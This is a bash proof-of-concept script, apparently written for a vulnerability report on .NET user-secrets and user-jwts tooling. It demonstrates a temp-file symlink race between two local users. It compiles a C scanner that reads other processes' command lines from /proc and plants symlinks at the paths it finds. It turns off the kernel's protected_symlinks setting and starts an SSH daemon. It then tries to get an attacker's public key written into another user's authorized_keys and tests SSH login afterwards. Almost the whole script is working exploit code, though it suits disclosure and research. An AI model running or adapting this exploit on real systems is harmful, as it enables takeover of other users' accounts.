#!/bin/bash
# Synthetic, inert two-UID temp-path probe: default denial detail + downstream SSH under non-default ps=0.
set -u

WORK=/tmp/v5e021
rm -rf "$WORK"
mkdir -p "$WORK/hook" "$WORK/fb2"
chmod 755 "$WORK"

echo "UTC_START=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "VICTIM_UID=$(id -u)"
echo "PROTECTED_SYMLINKS=$(cat /proc/sys/fs/protected_symlinks 2>/dev/null || echo unknown)"
dotnet --version
dotnet user-secrets --help 2>&1 | head -1

if ! id -u v5e021atk >/dev/null 2>&1; then sudo useradd -m -s /bin/bash v5e021atk; fi
sudo -H -u v5e021atk mkdir -p /home/v5e021atk/.ssh
if [ ! -f /home/v5e021atk/.ssh/id_ed25519 ]; then
  sudo -H -u v5e021atk ssh-keygen -q -t ed25519 -N '' -f /home/v5e021atk/.ssh/id_ed25519
fi
sudo chmod 700 /home/v5e021atk/.ssh
sudo chmod 600 /home/v5e021atk/.ssh/id_ed25519
sudo chmod 644 /home/v5e021atk/.ssh/id_ed25519.pub
PUBKEY="$(sudo cat /home/v5e021atk/.ssh/id_ed25519.pub)"
echo "ATTACKER_UID=$(id -u v5e021atk) VICTIM_UID=$(id -u)"
echo "ATTACKER_KEY_MODE=$(sudo stat -c %a /home/v5e021atk/.ssh/id_ed25519) PUBKEY_LEN=${#PUBKEY}"

cat > "$WORK/hook/global.json" <<'JSON'
{ "sdk": { "version": "11.0.101", "rollForward": "disable" } }
JSON
cat > "$WORK/hook/Program.cs" <<'CS'
Console.WriteLine("INERT");
CS
cat > "$WORK/hook/HookProbe.csproj" <<'XML'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net11.0</TargetFramework>
    <UserSecretsId>V5E021-HOOK-LINE-cc</UserSecretsId>
  </PropertyGroup>
  <Target Name="V5E021Delay" BeforeTargets="_ExtractUserSecretsMetadata">
    <Exec Command="sleep 5" />
  </Target>
</Project>
XML
cp "$WORK/hook/global.json" "$WORK/fb2/global.json"
python3 - "$PUBKEY" <<'PY' > "$WORK/fb2/SlowApp.cs"
import sys
key = sys.argv[1]
print(f'#:property UserSecretsId="{key}"')
for i in range(20000):
    print(f'#:property V5E021P{i}=x')
print('')
print('Console.WriteLine("INERT");')
PY

cat > "$WORK/scanner.c" <<'CEOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>

static const char *keys[2] = {"_UserSecretsMetadataFile=", "getResultOutputFile="};
static const char *kinds[2] = {"meta", "result"};

int main(int argc, char **argv) {
    if (argc < 4) return 2;
    const char *target = argv[1];
    const char *logpath = argv[2];
    double seconds = atof(argv[3]);
    FILE *log = fopen(logpath, "a");
    if (!log) return 3;
    setvbuf(log, NULL, _IOLBF, 0);
    char seen[128][256];
    int seen_count = 0;
    struct timespec st; clock_gettime(CLOCK_MONOTONIC, &st);
    for (;;) {
        struct timespec now; clock_gettime(CLOCK_MONOTONIC, &now);
        if ((now.tv_sec - st.tv_sec) + (now.tv_nsec - st.tv_nsec) / 1000000000.0 > seconds) break;
        DIR *d = opendir("/proc");
        if (!d) continue;
        struct dirent *e;
        while ((e = readdir(d)) != NULL) {
            if (e->d_name[0] < '0' || e->d_name[0] > '9') continue;
            char p[64];
            snprintf(p, sizeof(p), "/proc/%s/cmdline", e->d_name);
            int fd = open(p, O_RDONLY);
            if (fd < 0) continue;
            char buf[8192];
            ssize_t n = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (n <= 0) continue;
            buf[n] = 0;
            ssize_t off = 0;
            while (off < n) {
                const char *tok = buf + off;
                size_t tl = strnlen(tok, (size_t)(n - off));
                for (int k = 0; k < 2; k++) {
                    size_t kl = strlen(keys[k]);
                    const char *found = strstr(tok, keys[k]);
                    if (found != NULL) {
                        const char *val = found + kl;
                        size_t vl = strlen(val);
                        if (vl > 0 && vl < 500 && val[0] == '/') {
                            char path[512];
                            memcpy(path, val, vl); path[vl] = 0;
                            int known = 0;
                            for (int si = 0; si < seen_count; si++) {
                                if (strcmp(seen[si], path) == 0) { known = 1; break; }
                            }
                            if (!known && seen_count < 128) {
                                strncpy(seen[seen_count], path, 255);
                                seen[seen_count][255] = 0;
                                seen_count++;
                                if (symlink(target, path) == 0) {
                                    fprintf(log, "PLANTED kind=%s pid=%s path=%s target=%s\n",
                                            kinds[k], e->d_name, path, target);
                                } else {
                                    fprintf(log, "SEEN kind=%s pid=%s path=%s target=%s symlink_errno=%d\n",
                                            kinds[k], e->d_name, path, target, errno);
                                }
                                fflush(log);
                            }
                        }
                    }
                }
                off += (ssize_t)tl + 1;
            }
        }
        closedir(d);
    }
    fprintf(log, "SCAN_DONE\n");
    fclose(log);
    return 0;
}
CEOF
gcc -O2 -o "$WORK/scanner" "$WORK/scanner.c" && chmod 755 "$WORK/scanner"
echo "SCANNER_BUILD_RC=$?"

TARGET="$WORK/marker-target"
printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
rm -f /tmp/v5e021-hook-default.log
sudo -u v5e021atk "$WORK/scanner" "$TARGET" /tmp/v5e021-hook-default.log 60 &
for i in $(seq 1 50); do grep -q PLANTED /tmp/v5e021-hook-default.log 2>/dev/null && break; sleep 0.1; done
cd "$WORK/hook" || exit 1
dotnet restore HookProbe.csproj --nologo > hook-restore.log 2>&1
printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
echo "DEFAULT_START=$(date -u +%H:%M:%S.%N)"
dotnet user-secrets list --project HookProbe.csproj --verbose > hook-default.log 2>&1
DRC=$?
echo "DEFAULT_END=$(date -u +%H:%M:%S.%N) rc=$DRC TARGET=$(tr '\n' '|' < "$TARGET")"
echo "DEFAULT_ERROR_LINES=$(grep -iE 'permission denied|access to the path|could not write|write lines|MSB3491|MSB4018|error ' hook-default.log | tail -6 | tr '\n' '|' | cut -c1-1200)"
echo "DEFAULT_LOG_TAIL=$(tail -8 hook-default.log | tr '\n' '|' | cut -c1-1200)"
sudo pkill -f "$WORK/scanner" 2>/dev/null || true
sleep 0.3
echo "DEFAULT_SCAN=$(grep -E 'PLANTED|SEEN' /tmp/v5e021-hook-default.log | head -3 | tr '\n' '|')"

OLD_PS=$(cat /proc/sys/fs/protected_symlinks 2>/dev/null || echo 1)
if sudo sysctl -w fs.protected_symlinks=0 >/tmp/v5e021-sysctl.log 2>&1; then
  echo "SYSCTL_SET=OK value=$(cat /proc/sys/fs/protected_symlinks)"
else
  echo "SYSCTL_SET=FAILED $(head -1 /tmp/v5e021-sysctl.log)"
fi

# SSH target + daemon
AUTH="/home/runner/.ssh/authorized_keys"
mkdir -p /home/runner/.ssh; chmod 700 /home/runner/.ssh
printf 'ORIGINAL-AUTH\n' > "$AUTH"; chmod 600 "$AUTH"
if ! command -v sshd >/dev/null 2>&1; then
  sudo apt-get update -qq >/dev/null 2>&1
  sudo apt-get install -y -qq openssh-server >/dev/null 2>&1
fi
sudo mkdir -p /run/sshd
sudo ssh-keygen -A >/dev/null 2>&1
sudo /usr/sbin/sshd -p 2222 \
  -o PasswordAuthentication=no -o PubkeyAuthentication=yes -o PermitRootLogin=no \
  -o AuthorizedKeysFile=.ssh/authorized_keys -o StrictModes=yes \
  -o PidFile=/tmp/v5e021-sshd.pid -E /tmp/v5e021-sshd.log 2>/dev/null || true
sleep 1
echo "SSHD_PRESENT=$(pgrep -c sshd 2>/dev/null || echo 0)"
ssh_try() {
  sudo -H -u v5e021atk ssh -i /home/v5e021atk/.ssh/id_ed25519 -p 2222 \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o BatchMode=yes -o PasswordAuthentication=no -o ConnectTimeout=5 \
    runner@127.0.0.1 'id -un; printf V5E021_SSH_OK' 2>&1
}
B="$(ssh_try)"; BRC=$?
echo "SSH_BEFORE_RC=$BRC OUT=$(printf '%s' "$B" | tr '\n' '|' | cut -c1-250)"

cd "$WORK/fb2" || exit 1
dotnet restore SlowApp.cs --nologo > fb2-restore.log 2>&1
echo "FB2_RESTORE_RC=$?"
rm -f /tmp/v5e021-auth-scan.log
sudo -u v5e021atk "$WORK/scanner" "$AUTH" /tmp/v5e021-auth-scan.log 60 &
for i in $(seq 1 50); do grep -q PLANTED /tmp/v5e021-auth-scan.log 2>/dev/null && break; sleep 0.1; done
AH=0
for i in $(seq 1 5); do
  printf 'ORIGINAL-AUTH\n' > "$AUTH"; chmod 600 "$AUTH"
  echo "AUTH_START_$i=$(date -u +%H:%M:%S.%N)"
  dotnet user-jwts list --file SlowApp.cs > "auth-$i.log" 2>&1
  rc=$?
  echo "AUTH_END_$i=$(date -u +%H:%M:%S.%N) rc=$rc"
  if grep -q 'ssh-ed25519' "$AUTH"; then echo "AUTH_HIT_$i=YES"; AH=1; break; fi
done
sudo pkill -f "$WORK/scanner" 2>/dev/null || true
sleep 0.3
echo "AUTH_HITS=$AH AUTH_MODE=$(stat -c %a "$AUTH") AUTH_OWNER=$(stat -c %u "$AUTH")"
echo "AUTH_CONTENT=$(head -1 "$AUTH" | cut -c1-120)"
echo "AUTH_SCAN=$(grep -E 'PLANTED|SEEN' /tmp/v5e021-auth-scan.log | head -3 | tr '\n' '|')"
A="$(ssh_try)"; ARC=$?
echo "SSH_AFTER_RC=$ARC OUT=$(printf '%s' "$A" | tr '\n' '|' | cut -c1-250)"
echo "SSHD_LOG_TAIL=$(sudo tail -6 /tmp/v5e021-sshd.log 2>/dev/null | tr '\n' '|' | cut -c1-800)"
sudo sysctl -w fs.protected_symlinks="$OLD_PS" >/dev/null 2>&1 || true
echo "FINAL_PROTECTED_SYMLINKS=$(cat /proc/sys/fs/protected_symlinks 2>/dev/null || echo unknown)"
echo "UTC_END=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit 0
